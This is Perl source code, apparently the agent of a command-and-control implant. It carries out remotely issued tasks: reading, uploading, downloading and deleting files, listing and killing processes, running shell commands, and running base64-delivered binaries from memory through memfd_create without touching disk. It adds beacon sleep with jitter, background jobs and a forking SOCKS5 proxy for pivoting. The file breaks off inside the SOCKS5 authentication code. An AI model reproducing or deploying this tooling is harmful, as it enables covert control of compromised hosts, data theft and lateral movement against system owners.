#!/usr/bin/perl
use strict;
use warnings;
use utf8;
use Encode qw(decode);
use Fcntl qw(SEEK_SET);
use POSIX ();
use IO::Socket::INET;
use IO::Select;
use MIME::Base64;
use JSON::PP;
use Cwd;

# Global configuration variables
our $sleep_time = 5;      # Default sleep in seconds
our $jitter_percent = 0;   # Default jitter percentage (0-100)
our $should_terminate = 0; # Flag to terminate agent after sending response

#region Utility Functions
sub strip_ansi {
    my ($text) = @_;
    $text =~ s/\x1b\[[0-9;]*[a-zA-Z]//g;
    return $text;
}

sub format_mode {
    my ($m) = @_;
    # Determine file type from mode bits
    my $type = ($m & 0040000) ? 'd'  # directory
             : ($m & 0120000) == 0120000 ? 'l'  # symlink
             : '-';  # regular file
    
    my @bits = qw(r w x r w x r w x);
    my $perm = "";
    $perm .= ($m & (1 << (8-$_))) ? $bits[$_] : '-' for 0..8;
    return $type . $perm;
}

sub human_size {
    my ($s) = @_;
    return sprintf("%.1fK", $s/1024) if $s > 1024;
    return $s;
}

sub format_mtime {
    my ($t) = @_;
    my @lt = localtime($t);
    return sprintf("%04d-%02d-%02dT%02d:%02d:%02d",
        $lt[5] + 1900, $lt[4] + 1, $lt[3], $lt[2], $lt[1], $lt[0]);
}

sub get_id_info {
    my $uid = $<;
    my $gid = $( + 0;
    return {
        uid   => $uid,
        user  => getpwuid($uid) // $uid,
        gid   => $gid,
        group => getgrgid($gid) // $gid,
    };
}

sub format_id {
    my $uid = $<;
    my $gid = $( + 0;
    my $user = getpwuid($uid) // $uid;
    my $group = getgrgid($gid) // $gid;
    
    my @groups = split(' ', $();
    my @group_strs = map { 
        my $gname = getgrgid($_) // $_;
        "$_($gname)" 
    } @groups;
    
    return sprintf("uid=%d(%s) gid=%d(%s) groups=%s",
        $uid, $user, $gid, $group, join(',', @group_strs));
}

sub hostname {
    chomp(my $hostname = `hostname`);
    return $hostname;
}

sub str_to_hex {
    my ($str) = @_;
    return unpack('H*', $str);
}

sub hex_to_str {
    my ($hex) = @_;
    return pack('H*', $hex);
}
#endregion Utility Functions

#region Command Execution
# Run external command and capture output
sub run_cmd {
    my ($executable, $args) = @_;

    my @args = ();
    if (defined $args && $args ne "") {
        @args = split(/\s+/, $args);
    }

    my $output = "";
    my $pid;
    my $fh;
    
    if (@args) {
        $pid = open($fh, "-|", $executable, @args);
    } else {
        $pid = open($fh, "-|", $executable);
    }

    if (!defined $pid) {
        warn "run_cmd: failed to execute $executable: $!";
        return ("", 1);
    }

    while (<$fh>) {
        $output .= $_;
    }

    close($fh);
    my $exit = $? >> 8;

    return ($output, $exit);
}

# Execute binary from memory using memfd_create
sub run_memfd_content {
    my ($binary_content, $binary_name, @raw_args) = @_;

    # syscall numbers (x86_64)
    my $NR_memfd_create = 319;
    my $MFD_CLOEXEC     = 1;

    # create memfd
    my $name = "xprog";
    my $fd = syscall($NR_memfd_create, $name, $MFD_CLOEXEC);
    if ($fd < 0) {
        return ("", "", 1, "memfd_create failed: $!");
    }

    # write binary content into memfd
    my $off = 0;
    while ($off < length($binary_content)) {
        my $n = POSIX::write($fd, substr($binary_content, $off), length($binary_content) - $off);
        unless (defined $n) {
            return ("", "", 1, "write memfd failed: $!");
        }
        $off += $n;
    }
    POSIX::lseek($fd, 0, SEEK_SET);

    my $proc_path = "/proc/self/fd/$fd";

    # copy args into writable scalars
    my @args = map { my $a = "$_"; $a } @raw_args;

    # derive argv[0] from binary name
    my $argv0 = $binary_name;
    $argv0 =~ s!.*/!!;
    unshift @args, $argv0;

    # Create pipes for stdout and stderr
    pipe(my $stdout_read, my $stdout_write) or return ("", "", 1, "pipe failed: $!");
    pipe(my $stderr_read, my $stderr_write) or return ("", "", 1, "pipe failed: $!");

    # fork to execute
    my $pid = fork();
    unless (defined $pid) {
        return ("", "", 1, "fork failed: $!");
    }

    if ($pid == 0) {
        # child: redirect stdout/stderr and exec memfd
        close($stdout_read);
        close($stderr_read);
        
        open(STDOUT, ">&", $stdout_write) or die "dup stdout: $!";
        open(STDERR, ">&", $stderr_write) or die "dup stderr: $!";
        
        close($stdout_write);
        close($stderr_write);
        
        exec { $proc_path } @args;
        die "exec failed: $!";
    }

    # parent: close write ends and read output
    close($stdout_write);
    close($stderr_write);

    my $stdout = "";
    my $stderr = "";
    
    while (<$stdout_read>) {
        $stdout .= $_;
    }
    close($stdout_read);
    
    while (<$stderr_read>) {
        $stderr .= $_;
    }
    close($stderr_read);

    waitpid($pid, 0);
    my $exit_code = $? >> 8;
    
    return ($stdout, $stderr, $exit_code, "");
}


sub stream_output_to_files {
    my ($stdout_read, $stderr_read, $stdout_file, $stderr_file) = @_;
    
    open(my $stdout_fh, ">:utf8", $stdout_file) or return ("Failed to open stdout file: $!", "", 1);
    open(my $stderr_fh, ">:utf8", $stderr_file) or return ("Failed to open stderr file: $!", "", 1);
    
    my $stdout_content = "";
    my $stderr_content = "";
    my $select = IO::Select->new($stdout_read, $stderr_read);
    
    while (my @ready = $select->can_read()) {
        foreach my $fh (@ready) {
            my $buffer;
            my $n = sysread($fh, $buffer, 4096);
            
            if (!defined $n || $n == 0) {
                $select->remove($fh);
                close($fh);
            } else {
                my $decoded = eval { decode('UTF-8', $buffer, Encode::FB_DEFAULT) } || $buffer;
                my $cleaned = strip_ansi($decoded);
                
                if ($fh == $stdout_read) {
                    $stdout_content .= $cleaned;
                    print $stdout_fh $cleaned;
                    $stdout_fh->flush();
                } else {
                    $stderr_content .= $cleaned;
                    print $stderr_fh $cleaned;
                    $stderr_fh->flush();
                }
            }
        }
    }
    
    close($stdout_fh);
    close($stderr_fh);
    
    return ($stdout_content, $stderr_content, 0);
}

# Bidirectional data relay between two handles
sub bidirectional_relay {
    my ($handle1, $handle2, $buffer_size, $timeout, $log_callback) = @_;
    $buffer_size ||= 8192;
    $timeout ||= 30;
    
    my $select = IO::Select->new($handle1, $handle2);
    my $bytes1_to_2 = 0;
    my $bytes2_to_1 = 0;
    
    while (1) {
        my @ready = $select->can_read($timeout);
        if (@ready == 0) {
            $log_callback->("timeout", $bytes1_to_2, $bytes2_to_1) if $log_callback;
            last;
        }
        
        foreach my $socket (@ready) {
            my $data;
            my $n = $socket->sysread($data, $buffer_size);
            
            if (!defined $n || $n == 0) {
                $log_callback->("closed", $bytes1_to_2, $bytes2_to_1) if $log_callback;
                return ($bytes1_to_2, $bytes2_to_1);
            }
            
            if ($socket == $handle1) {
                $handle2->syswrite($data);
                $bytes1_to_2 += $n;
            } else {
                $handle1->syswrite($data);
                $bytes2_to_1 += $n;
            }
        }
    }
    
    return ($bytes1_to_2, $bytes2_to_1);
}

#endregion Command Execution

#region Job Management
# Job storage: hash of job_id => { pid, task_id, command, status, result, command_string, stdout_file, stderr_file }
my %jobs = ();
my $next_job_id = 1;
# Current working directory
my $current_directory = Cwd::getcwd();

# Start a new background job with streaming output
sub start_job {
    my ($task_id, $command, $data) = @_;
    
    my $job_id = $next_job_id++;
    
    # Create output files for streaming
    my $stdout_file = "/tmp/perlyite_job_${job_id}_stdout.tmp";
    my $stderr_file = "/tmp/perlyite_job_${job_id}_stderr.tmp";
    my $result_file = "/tmp/perlyite_job_${job_id}.tmp";
    
    my $pid = fork();
    
    if (!defined $pid) {
        warn "Failed to fork job: $!\n";
        return undef;
    }
    
    if ($pid == 0) {
        # Child process - execute command with streaming output
        my $result = execute_command_streaming($command, $data, $task_id, $stdout_file, $stderr_file);
        
        # Write result to temp file for parent to read
        if (open(my $fh, ">", $result_file)) {
            my $json = eval { JSON::PP->new->utf8->encode($result); };
            print $fh ($json || "{}");
            close($fh);
        }
        
        exit(0);
    }
    
    my $command_string = build_command_string($command, $data);
    
    # Parent process - store job info
    $jobs{$job_id} = {
        pid => $pid,
        task_id => $task_id,
        command => $command,
        command_string => $command_string,
        status => 'running',
        result => undef,
        start_time => time(),
        stdout_file => $stdout_file,
        stderr_file => $stderr_file,
        result_file => $result_file
    };
    
    return $job_id;
}


# Check for completed jobs and collect results
sub check_jobs {
    my @completed_json_results = ();
    
    foreach my $job_id (keys %jobs) {
        my $job = $jobs{$job_id};
        next unless $job->{status} eq 'running';
        
        my $result = waitpid($job->{pid}, POSIX::WNOHANG());
        
        if ($result > 0) {
            $job->{status} = 'completed';
            
            if (-f $job->{result_file}) {
                open(my $fh, "<", $job->{result_file});
                my $json = do { local $/; <$fh> };
                close($fh);
                
                push @completed_json_results, $json;
                
                # Clean up all temp files
                unlink($job->{result_file});
                unlink($job->{stdout_file}) if -f $job->{stdout_file};
                unlink($job->{stderr_file}) if -f $job->{stderr_file};
            }
            
            delete $jobs{$job_id};
        }
    }
    
    return @completed_json_results;
}

# Stop a running job
sub stop_job {
    my ($job_id) = @_;
    
    if (exists $jobs{$job_id}) {
        my $job = $jobs{$job_id};
        if ($job->{status} eq 'running') {
            kill('TERM', $job->{pid});
            waitpid($job->{pid}, 0);
            $job->{status} = 'killed';
        }
        delete $jobs{$job_id};
        return 1;
    }
    
    return 0;
}


# Create standardized command response
sub create_response {
    my ($command, $task_id, %fields) = @_;
    return {
        command => $command,
        taskId => $task_id,
        %fields
    };
}

# Resolve relative path to absolute
sub resolve_path {
    my ($path) = @_;
    return $path if $path =~ m{^/};
    return "$current_directory/$path";
}

# Read file content safely
sub read_file_content {
    my ($path, $binary) = @_;
    my $mode = $binary ? "<:raw" : "<:utf8";
    open(my $fh, $mode, $path) or return undef;
    my $content = do { local $/; <$fh> };
    close($fh);
    return $content;
}

# Write file content safely
sub write_file_content {
    my ($path, $content, $binary) = @_;
    my $mode = $binary ? ">:raw" : ">:utf8";
    open(my $fh, $mode, $path) or return 0;
    print $fh $content;
    close($fh);
    return 1;
}

# Read job output files
sub read_job_output {
    my ($stdout_file, $stderr_file) = @_;
    my $stdout = "";
    my $stderr = "";
    
    if (-f $stdout_file) {
        $stdout = read_file_content($stdout_file) // "";
    }
    if (-f $stderr_file) {
        $stderr = read_file_content($stderr_file) // "";
    }
    
    return ($stdout, $stderr);
}

# Parse run command arguments
sub parse_run_command {
    my ($data) = @_;
    
    if (exists $data->{cmdline}) {
        my $cmd_string = $data->{cmdline};
        return ($1, $2 || "") if $cmd_string =~ /^(\S+)(?:\s+(.*))?$/;
        return ($cmd_string, "");
    } elsif (exists $data->{executable}) {
        return ($data->{executable}, $data->{args} || "");
    }
    
    return ("/bin/sh", "");
}

# Build command string for display
sub build_command_string {
    my ($command, $data) = @_;
    
    if ($command eq "run" || $command eq "runfd") {
        if (exists $data->{cmdline}) {
            return "$command $data->{cmdline}";
        } elsif (exists $data->{executable}) {
            my $str = "$command $data->{executable}";
            $str .= " $data->{args}" if exists $data->{args};
            return $str;
        }
    } elsif ($command eq "ls") {
        return "$command " . ($data->{path} || ".");
    } elsif (exists $data->{path}) {
        return "$command $data->{path}";
    }
    
    return $command;
}

#region Command Handlers
sub cmd_cat {
    my ($data, $task_id) = @_;
    my $path = $data->{path};
    my $content = ($path && -f $path) ? read_file_content($path, 1) : undef;
    
    return $content
        ? create_response("cat", $task_id, path => $path, content => encode_base64($content, ""))
        : create_response("cat", $task_id, path => $path, error => "File not found or not readable");
}

sub cmd_cd {
    my ($data, $task_id) = @_;
    my $path = $data->{path};
    my $target_path = resolve_path($path);
    
    if (-d $target_path) {
        $current_directory = Cwd::abs_path($target_path);
        return create_response("cd", $task_id, path => $path, new_path => $current_directory);
    }
    return create_response("cd", $task_id, path => $path, error => "Directory not found: $target_path");
}

sub cmd_pwd {
    my ($data, $task_id) = @_;
    return create_response("pwd", $task_id, path => $current_directory, output => $current_directory);
}

sub cmd_ls {
    my ($data, $task_id) = @_;
    my $path = $data->{path} || $current_directory;
    $path = $current_directory if $path eq "." || $path eq "";
    $path = "$current_directory/$path" unless $path =~ m{^/};
    
    return create_response("ls", $task_id, path => $path, error => "Directory not found") unless -d $path;
    
    opendir(my $dh, $path) or return create_response("ls", $task_id, path => $path, error => "Cannot open directory: $!");
    my @files;
    
    while (my $entry = readdir($dh)) {
        next if $entry =~ /^\.{1,2}$/;
        my $full = ($path eq "/") ? "/$entry" : "$path/$entry";
        my @st = lstat($full);
        
        # Determine file type from mode bits
        my $mode = $st[2];
        my $is_dir = ($mode & 0040000) ? JSON::PP::true : JSON::PP::false;
        my $is_link = ($mode & 0120000) == 0120000;
        
        push @files, {
            Name => $entry,
            FullName => $full,
            IsDirectory => $is_dir,
            Length => $st[7],
            LastWriteTime => format_mtime($st[9]),
            Mode => format_mode($mode),
            Owner => getpwuid($st[4]) || $st[4],
            Group => getgrgid($st[5]) || $st[5],
            Nlink => $st[3],
            Target => ($is_link ? readlink($full) : undef)
        };
    }
    closedir($dh);
    
    return create_response("ls", $task_id, path => $path, files => \@files);
}

sub cmd_run {
    my ($data, $task_id) = @_;
    my ($executable, $args) = parse_run_command($data);
    my ($output, $exit_code) = run_cmd($executable, $args);
    
    return create_response("run", $task_id,
        path => "", executable => $executable, args => $args,
        stdout => $output, exitCode => $exit_code
    );
}

sub cmd_download {
    my ($data, $task_id) = @_;
    my $path = $data->{path};
    my $empty = create_response("download", $task_id, path => $path || "", file_id => "", size => 0, content => "");
    
    return $empty if !$path || !-e $path || -d $path;
    
    my $content = read_file_content($path, 1);
    return $empty unless defined $content;
    
    return create_response("download", $task_id,
        path => $path, file_id => $task_id,
        size => length($content), content => encode_base64($content, "")
    );
}

sub cmd_upload {
    my ($data, $task_id) = @_;
    my $path = $data->{path};
    my $content_b64 = $data->{content};
    
    return create_response("upload", $task_id, path => $path || "", output => "Missing path or content")
        if !$path || !$content_b64;
    
    my $content = decode_base64($content_b64);
    my $target_path = resolve_path($path);
    my $success = write_file_content($target_path, $content, 1);
    
    return create_response("upload", $task_id, path => $path,
        output => $success ? "success" : "Failed to write file: $!"
    );
}

sub cmd_rm {
    my ($data, $task_id) = @_;
    my $path = $data->{path};
    
    return create_response("rm", $task_id, path => "", output => "Missing path parameter") unless $path;
    
    my $target_path = resolve_path($path);
    my ($success, $error) = (0, "");
    
    if (-e $target_path) {
        $success = -d $target_path ? rmdir($target_path) : unlink($target_path);
        $error = "Failed to remove: $!" unless $success;
    } else {
        $error = "Path does not exist: $target_path";
    }
    
    return create_response("rm", $task_id, path => $path, output => $success ? "success" : $error);
}

sub cmd_runfd {
    my ($data, $task_id) = @_;
    my $binary_b64 = $data->{binary};
    my $args = $data->{args} || "";
    my $binary_name = "memfd_binary";
    
    return create_response("runfd", $task_id,
        path => "", executable => $binary_name, args => $args,
        stdout => "", stderr => "", exitCode => 1, output => "Missing binary content"
    ) unless $binary_b64;
    
    my $binary_content = decode_base64($binary_b64);
    my ($stdout, $stderr, $exit_code, $error) = run_memfd_content($binary_content, $binary_name, split(/\s+/, $args));
    
    return $error
        ? create_response("runfd", $task_id, path => "", executable => $binary_name, args => $args,
            stdout => "", stderr => $error, exitCode => 1)
        : create_response("runfd", $task_id, path => "", executable => $binary_name, args => $args,
            stdout => $stdout, stderr => $stderr, exitCode => $exit_code);
}

sub cmd_sleep {
    my ($data, $task_id) = @_;
    my $new_sleep = $data->{sleep};
    my $new_jitter = $data->{jitter} || 0;
    
    return create_response("sleep", $task_id, output => "Missing sleep parameter", error => "Missing sleep parameter")
        unless defined $new_sleep;
    
    $sleep_time = $new_sleep;
    $jitter_percent = $new_jitter;
    my $message = "Sleep updated to ${new_sleep}s";
    $message .= " with ${new_jitter}% jitter" if $new_jitter > 0;
    
    return create_response("sleep", $task_id, output => $message, sleep => $new_sleep, jitter => $new_jitter);
}

sub cmd_id {
    my ($data, $task_id) = @_;
    return create_response("id", $task_id, output => format_id());
}

sub cmd_ps {
    my ($data, $task_id) = @_;
    my $ps_cmd = "ps -eo pid,user,comm --no-headers";
    
    open(my $ps_fh, "-|", $ps_cmd) or return create_response("ps", $task_id,
        output => "Failed to execute ps command",
        error => "Failed to execute ps command: $!"
    );
    
    my @lines = (sprintf("%-10s %-15s %s", "PID", "USER", "COMMAND"), "-" x 60);
    
    while (my $line = <$ps_fh>) {
        chomp($line);
        if ($line =~ /^\s*(\d+)\s+(\S+)\s+(.+)$/) {
            push @lines, sprintf("%-10s %-15s %s", $1, $2, $3);
        }
    }
    close($ps_fh);
    
    return create_response("ps", $task_id, output => join("\n", @lines));
}

sub cmd_kill {
    my ($data, $task_id) = @_;
    my $pid = $data->{pid};
    
    return create_response("kill", $task_id, output => "Invalid PID: $pid", error => "Invalid PID")
        unless defined $pid && $pid =~ /^\d+$/;
    
    my $success = kill(15, $pid);
    return $success
        ? create_response("kill", $task_id, output => "Process $pid killed successfully")
        : create_response("kill", $task_id, output => "Failed to kill process $pid: $!", error => "Failed to kill process $pid: $!");
}

sub cmd_terminate {
    my ($data, $task_id) = @_;
    $should_terminate = 1;
    return create_response("terminate", $task_id, output => "Agent terminating...");
}

sub cmd_jobs {
    my ($data, $task_id) = @_;
    my @job_list;
    
    foreach my $job_id (sort { $a <=> $b } keys %jobs) {
        my $job = $jobs{$job_id};
        push @job_list, {
            job_id => $job_id,
            task_id => $job->{task_id},
            command => $job->{command_string},
            status => $job->{status},
            runtime => time() - $job->{start_time}
        };
    }
    
    return create_response("jobs", $task_id, jobs => \@job_list);
}

sub cmd_jobout {
    my ($data, $task_id) = @_;
    my $job_id = int($data->{job_id} || 0);
    
    return create_response("jobout", $task_id, error => "Job not found: $job_id")
        unless $job_id && exists $jobs{$job_id};
    
    my $job = $jobs{$job_id};
    my ($stdout, $stderr) = read_job_output($job->{stdout_file}, $job->{stderr_file});
    
    return create_response("jobout", $task_id,
        job_id => int($job_id),
        command_string => $job->{command_string},
        status => $job->{status},
        stdout => $stdout,
        stderr => $stderr
    );
}

sub cmd_jobkill {
    my ($data, $task_id) = @_;
    my $job_id = int($data->{job_id} || 0);
    
    return create_response("jobkill", $task_id, error => "Job not found: $job_id")
        unless $job_id && exists $jobs{$job_id};
    
    my $job = $jobs{$job_id};
    
    if ($job->{status} eq 'running') {
        kill('TERM', $job->{pid});
        sleep(1);
        
        my $result = waitpid($job->{pid}, POSIX::WNOHANG());
        if ($result == 0) {
            kill('KILL', $job->{pid});
            waitpid($job->{pid}, 0);
        }
        
        $job->{status} = 'killed';
    }
    
    my ($stdout, $stderr) = read_job_output($job->{stdout_file}, $job->{stderr_file});
    
    unlink($job->{stdout_file}) if -f $job->{stdout_file};
    unlink($job->{stderr_file}) if -f $job->{stderr_file};
    unlink($job->{result_file}) if -f $job->{result_file};
    
    my $response = create_response("jobkill", $task_id,
        job_id => int($job_id),
        command_string => $job->{command_string},
        stdout => $stdout,
        stderr => $stderr
    );
    
    delete $jobs{$job_id};
    return $response;
}
#endregion Command Handlers

# Command dispatch table
my %command_handlers = (
    cat       => \&cmd_cat,
    cd        => \&cmd_cd,
    pwd       => \&cmd_pwd,
    ls        => \&cmd_ls,
    run       => \&cmd_run,
    download  => \&cmd_download,
    upload    => \&cmd_upload,
    rm        => \&cmd_rm,
    runfd     => \&cmd_runfd,
    sleep     => \&cmd_sleep,
    id        => \&cmd_id,
    ps        => \&cmd_ps,
    kill      => \&cmd_kill,
    terminate => \&cmd_terminate,
    jobs      => \&cmd_jobs,
    jobout    => \&cmd_jobout,
    jobkill   => \&cmd_jobkill,
);

# Execute a command using dispatch table
sub execute_command {
    my ($command, $data, $task_id) = @_;
    
    my $handler = $command_handlers{$command};
    return $handler->($data, $task_id) if $handler;
    
    # Unknown command
    return create_response($command, $task_id, error => "Unknown command: $command");
}

# Execute command with streaming output (for background jobs)
sub execute_command_streaming {
    my ($command, $data, $task_id, $stdout_file, $stderr_file) = @_;
    
    # Only run and runfd need special streaming handling
    if ($command eq "run") {
        my $executable;
        my $args;
        
        if (exists $data->{cmdline}) {
            my $cmd_string = $data->{cmdline};
            if ($cmd_string =~ /^(\S+)(?:\s+(.*))?$/) {
                $executable = $1;
                $args = $2 || "";
            } else {
                $executable = $cmd_string;
                $args = "";
            }
        } elsif (exists $data->{executable}) {
            $executable = $data->{executable};
            $args = $data->{args} || "";
        } else {
            $executable = "/bin/sh";
            $args = "";
        }
        
        my ($stdout, $stderr, $exit_code) = run_cmd_streaming($executable, $args, $stdout_file, $stderr_file);
        
        return {
            path => "",
            command => "run",
            taskId => $task_id,
            executable => $executable,
            args => $args,
            stdout => $stdout,
            stderr => $stderr,
            exitCode => $exit_code
        };
    }
    elsif ($command eq "runfd") {
        my $binary_b64 = $data->{binary};
        my $args = $data->{args} || "";
        my $binary_name = "memfd_binary";
        
        if (!$binary_b64) {
            return {
                path => "",
                command => "runfd",
                taskId => $task_id,
                executable => $binary_name,
                args => $args,
                stdout => "",
                stderr => "",
                exitCode => 1,
                output => "Missing binary content"
            };
        }
        
        my $binary_content = decode_base64($binary_b64);
        my ($stdout, $stderr, $exit_code, $error) = run_memfd_streaming($binary_content, $binary_name, $stdout_file, $stderr_file, split(/\s+/, $args));
        
        if ($error) {
            return {
                path => "",
                command => "runfd",
                taskId => $task_id,
                executable => $binary_name,
                args => $args,
                stdout => "",
                stderr => $error,
                exitCode => 1
            };
        }
        
        return {
            path => "",
            command => "runfd",
            taskId => $task_id,
            executable => $binary_name,
            args => $args,
            stdout => $stdout,
            stderr => $stderr,
            exitCode => $exit_code
        };
    }
    else {
        # For other commands, use regular execution
        return execute_command($command, $data, $task_id);
    }
}

# Run command with streaming output to files
sub run_cmd_streaming {
    my ($executable, $args, $stdout_file, $stderr_file) = @_;
    
    my @args = defined $args && $args ne "" ? split(/\s+/, $args) : ();
    
    pipe(my $stdout_read, my $stdout_write) or return ("", "pipe failed: $!", 1);
    pipe(my $stderr_read, my $stderr_write) or return ("", "pipe failed: $!", 1);
    
    my $pid = fork();
    return ("", "fork failed: $!", 1) if !defined $pid;
    
    if ($pid == 0) {
        close($stdout_read);
        close($stderr_read);
        open(STDOUT, ">&", $stdout_write) or die "dup stdout: $!";
        open(STDERR, ">&", $stderr_write) or die "dup stderr: $!";
        close($stdout_write);
        close($stderr_write);
        
        @args ? exec { $executable } $executable, @args : exec { $executable } $executable;
        die "exec failed: $!";
    }
    
    close($stdout_write);
    close($stderr_write);
    
    my ($stdout_content, $stderr_content) = stream_output_to_files($stdout_read, $stderr_read, $stdout_file, $stderr_file);
    
    waitpid($pid, 0);
    my $exit_code = $? >> 8;
    
    return ($stdout_content, $stderr_content, $exit_code);
}

# Run memfd with streaming output
sub run_memfd_streaming {
    my ($binary_content, $binary_name, $stdout_file, $stderr_file, @raw_args) = @_;
    
    my $NR_memfd_create = 319;  # syscall number (x86_64)
    my $MFD_CLOEXEC = 1;
    
    my $name = "xprog";  # Must be a mutable variable for syscall
    my $fd = syscall($NR_memfd_create, $name, $MFD_CLOEXEC);
    return ("", "", 1, "memfd_create failed: $!") if $fd < 0;
    
    my $off = 0;
    while ($off < length($binary_content)) {
        my $n = POSIX::write($fd, substr($binary_content, $off), length($binary_content) - $off);
        return ("", "", 1, "write memfd failed: $!") unless defined $n;
        $off += $n;
    }
    POSIX::lseek($fd, 0, SEEK_SET);
    
    # Create mutable copies of args
    my @args = map { "$_" } @raw_args;
    my $argv0 = $binary_name;
    $argv0 =~ s!.*/!!;
    unshift @args, $argv0;
    
    pipe(my $stdout_read, my $stdout_write) or return ("", "", 1, "pipe failed: $!");
    pipe(my $stderr_read, my $stderr_write) or return ("", "", 1, "pipe failed: $!");
    
    my $pid = fork();
    return ("", "", 1, "fork failed: $!") unless defined $pid;
    
    if ($pid == 0) {
        close($stdout_read);
        close($stderr_read);
        open(STDOUT, ">&", $stdout_write) or die "dup stdout: $!";
        open(STDERR, ">&", $stderr_write) or die "dup stderr: $!";
        close($stdout_write);
        close($stderr_write);
        
        exec { "/proc/self/fd/$fd" } @args;
        die "exec failed: $!";
    }
    
    close($stdout_write);
    close($stderr_write);
    
    my ($stdout_content, $stderr_content) = stream_output_to_files($stdout_read, $stderr_read, $stdout_file, $stderr_file);
    
    waitpid($pid, 0);
    my $exit_code = $? >> 8;
    
    return ($stdout_content, $stderr_content, $exit_code, "");
}

#endregion Job Management

#region SOCKS5 Proxy Server
# SOCKS5 tunnel storage: hash of port => { pid, address, auth, username, password }
my %socks_tunnels = ();

# Log SOCKS5 activity (debugging)
sub log_socks5 {
    my ($port, $message) = @_;
    my $log_file = "/tmp/perlyite_socks_${port}.log";
    if (open(my $fh, ">>", $log_file)) {
        my $timestamp = POSIX::strftime("%Y-%m-%d %H:%M:%S", localtime());
        print $fh "[$timestamp] $message\n";
        close($fh);
    }
}

# Load SOCKS5 tunnels from disk
sub load_socks_tunnels {
    my $tunnel_dir = "/tmp";
    opendir(my $dh, $tunnel_dir) or return;
    
    while (my $file = readdir($dh)) {
        if ($file =~ /^perlyite_socks_(\d+)\.info$/) {
            my $port = $1;
            my $info_file = "$tunnel_dir/$file";
            
            if (-f $info_file) {
                open(my $fh, "<", $info_file);
                my $json = do { local $/; <$fh> };
                close($fh);
                
                eval {
                    my $data = JSON::PP->new->utf8->decode($json);
                    my $pid = $data->{pid};
                    
                    # Check if process is still running
                    if (kill(0, $pid)) {
                        $socks_tunnels{$port} = $data;
                    } else {
                        # Process dead, clean up file
                        unlink($info_file);
                    }
                };
            }
        }
    }
    closedir($dh);
}

# Save SOCKS5 tunnel info to disk
sub save_socks_tunnel {
    my ($port, $data) = @_;
    my $info_file = "/tmp/perlyite_socks_${port}.info";
    
    open(my $fh, ">", $info_file) or return;
    print $fh JSON::PP->new->utf8->encode($data);
    close($fh);
}

# Remove SOCKS5 tunnel info from disk
sub remove_socks_tunnel {
    my ($port) = @_;
    my $info_file = "/tmp/perlyite_socks_${port}.info";
    unlink($info_file) if -f $info_file;
}

# Start a SOCKS5 proxy server
sub start_socks5_server {
    my ($port, $address, $auth, $username, $password) = @_;
    
    # Load existing tunnels
    load_socks_tunnels();
    
    # Check if port is already in use
    if (exists $socks_tunnels{$port}) {
        return (0, "SOCKS5 server already running on port $port");
    }
    
    my $pid = fork();
    if (!defined $pid) {
        return (0, "Failed to fork SOCKS5 server process");
    }
    
    if ($pid == 0) {
        # Child process - run SOCKS5 server
        eval {
            run_socks5_server($port, $address, $auth, $username, $password);
        };
        exit(0);
    }
    
    # Parent process - store tunnel info
    my $tunnel_info = {
        pid => $pid,
        address => $address,
        auth => $auth,
        username => $username,
        password => $password,
        start_time => time()
    };
    
    $socks_tunnels{$port} = $tunnel_info;
    save_socks_tunnel($port, $tunnel_info);
    
    return (1, "SOCKS5 server started on $address:$port");
}

# Stop a SOCKS5 proxy server
sub stop_socks5_server {
    my ($port) = @_;
    
    # Load existing tunnels
    load_socks_tunnels();
    
    if (!exists $socks_tunnels{$port}) {
        return (0, "No SOCKS5 server running on port $port");
    }
    
    my $tunnel = $socks_tunnels{$port};
    kill('TERM', $tunnel->{pid});
    sleep(1);  # Give it time to terminate
    
    # Force kill if still running
    if (kill(0, $tunnel->{pid})) {
        kill('KILL', $tunnel->{pid});
    }
    
    waitpid($tunnel->{pid}, POSIX::WNOHANG());
    
    delete $socks_tunnels{$port};
    remove_socks_tunnel($port);
    
    return (1, "SOCKS5 server stopped on port $port");
}

# Run SOCKS5 server (in child process)
sub run_socks5_server {
    my ($port, $address, $auth, $username, $password) = @_;
    
    log_socks5($port, "Starting SOCKS5 server on $address:$port");
    
    my $server = IO::Socket::INET->new(
        LocalAddr => $address,
        LocalPort => $port,
        Proto     => 'tcp',
        Listen    => 10,
        ReuseAddr => 1,
    ) or die "Cannot create SOCKS5 server: $!";
    
    log_socks5($port, "Server socket created, listening for connections");
    
    my $select = IO::Select->new($server);
    
    while (1) {
        my @ready = $select->can_read(1);  # 1 second timeout to reap children
        
        # Reap any finished child processes
        while ((my $kid = waitpid(-1, POSIX::WNOHANG())) > 0) {
            # Child process finished
        }
        
        foreach my $socket (@ready) {
            if ($socket == $server) {
                # New client connection
                my $client = $server->accept();
                if ($client) {
                    my $client_addr = $client->peerhost() . ":" . $client->peerport();
                    log_socks5($port, "New connection from $client_addr");
                    
                    # Fork to handle this connection
                    my $pid = fork();
                    if (!defined $pid) {
                        log_socks5($port, "Failed to fork for connection from $client_addr");
                        $client->close();
                        next;
                    }
                    
                    if ($pid == 0) {
                        # Child process - handle this client
                        $server->close();  # Child doesn't need server socket
                        handle_socks5_client($client, $auth, $username, $password, $port);
                        $client->close();
                        exit(0);
                    }
                    
                    # Parent process - continue accepting connections
                    $client->close();  # Parent doesn't need client socket
                }
            }
        }
    }
}

# Handle SOCKS5 client connection
sub handle_socks5_client {
    my ($client, $auth, $username, $password, $port) = @_;
    
    # Read greeting from client
    my $data;
    my $n = $client->sysread($data, 2);
    return 0 if !defined $n || $n < 2;
    
    my ($version, $nmethods) = unpack('CC', $data);
    return 0 if $version != 5;  # Must be SOCKS5
    
    # Read authentication methods
    $n = $client->sysread($data, $nmethods);
    return 0 if !defined $n || $n < $nmethods;
    
    my @methods = unpack('C*', $data);
    
    # Decide authentication method
    my $chosen_method;
    if ($auth) {
        # Check if client supports username/password auth (method 2)
        if (grep { $_ == 2 } @methods) {
            $chosen_method = 2;
        } else {
            # Client doesn't support required auth method
            $client->syswrite(pack('CC', 5, 0xFF));
            return 0;
        }
    } else {
        # No authentication required (method 0)
        if (grep { $_ == 0 } @methods) {
            $chosen_method = 0;
        } else {
            $client->syswrite(pack('CC', 5, 0xFF));
            return 0;
        }
    }
    
    # Send authentication method response
    $client->syswrite(pack('CC', 5, $chosen_method));
    
    # Handle authentication if required
    if ($chosen_method == 2) {
        # Read username/password
        $n = $client->sysread($data, 2);
        return 0 if !defined $n || $n < 2;
        
        my ($auth_version, $ulen) = unpack('CC', $data);
        return 0 if $auth_version != 1;
        
        $n = $client->sysread($data, $ulen);
        return 0 if !defined $n || $n < $ulen;
        my $client_username = $data;
        
        $n = $client->sysread($data, 1);
        return 0 if !defined $n || $n < 1;
        my $plen = unpack('C', $data);
        
        $n = $client->sysread($data, $plen);
